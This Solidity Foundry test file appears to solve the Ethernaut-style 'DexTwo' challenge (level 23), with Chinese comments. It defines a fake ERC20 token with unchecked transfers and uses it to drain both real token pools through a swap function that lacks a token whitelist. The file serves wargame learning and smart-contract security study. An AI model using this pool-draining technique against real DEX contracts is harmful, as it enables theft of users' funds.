// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {DexTwoFactory} from "../src/levels/DexTwoFactory.sol";
import {DexTwo} from "../src/levels/DexTwo.sol";
import {IERC20} from "openzeppelin-contracts-08/token/ERC20/IERC20.sol";

// 假 ERC20：transferFrom 不查余额和授权（只要满足 swap 的接口调用即可）
contract EvilToken {
    mapping(address => uint256) public balances;

    function mint(address to, uint256 amount) external {
        balances[to] += amount;
    }

    function balanceOf(address a) external view returns (uint256) {
        return balances[a];
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balances[msg.sender] -= amount;
        balances[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balances[from] -= amount;
        balances[to] += amount;
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

// Level 23: DexTwo
// swap 无 token 白名单 → 注入假币参与定价：amount == Dex 假币余额 → 整池抽出
contract Level23_DexTwo_Test is Test {
    address public player = makeAddr("player");
    DexTwoFactory public factory;
    DexTwo public instance;

    function setUp() public {
        factory = new DexTwoFactory();
        instance = DexTwo(factory.createInstance(player));
    }

    function test_Solve() public {
        address t1 = instance.token1();
        address t2 = instance.token2();

        EvilToken evil = new EvilToken();
        evil.mint(address(this), 10);

        // ① 让 Dex "持有" 1 个假币（防除零）
        evil.transfer(address(instance), 1);

        // ② 假币 → token1：1 * 100 / 1 = 100，抽干
        instance.swap(address(evil), t1, 1);
        assertEq(IERC20(t1).balanceOf(address(instance)), 0, "token1 not drained");

        // ③ 假币 → token2：Dex 现在持 2 个假币，2 * 100 / 2 = 100，抽干
        instance.swap(address(evil), t2, 2);

        assertEq(IERC20(t2).balanceOf(address(instance)), 0, "token2 not drained");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 23 not cleared"
        );
    }
}
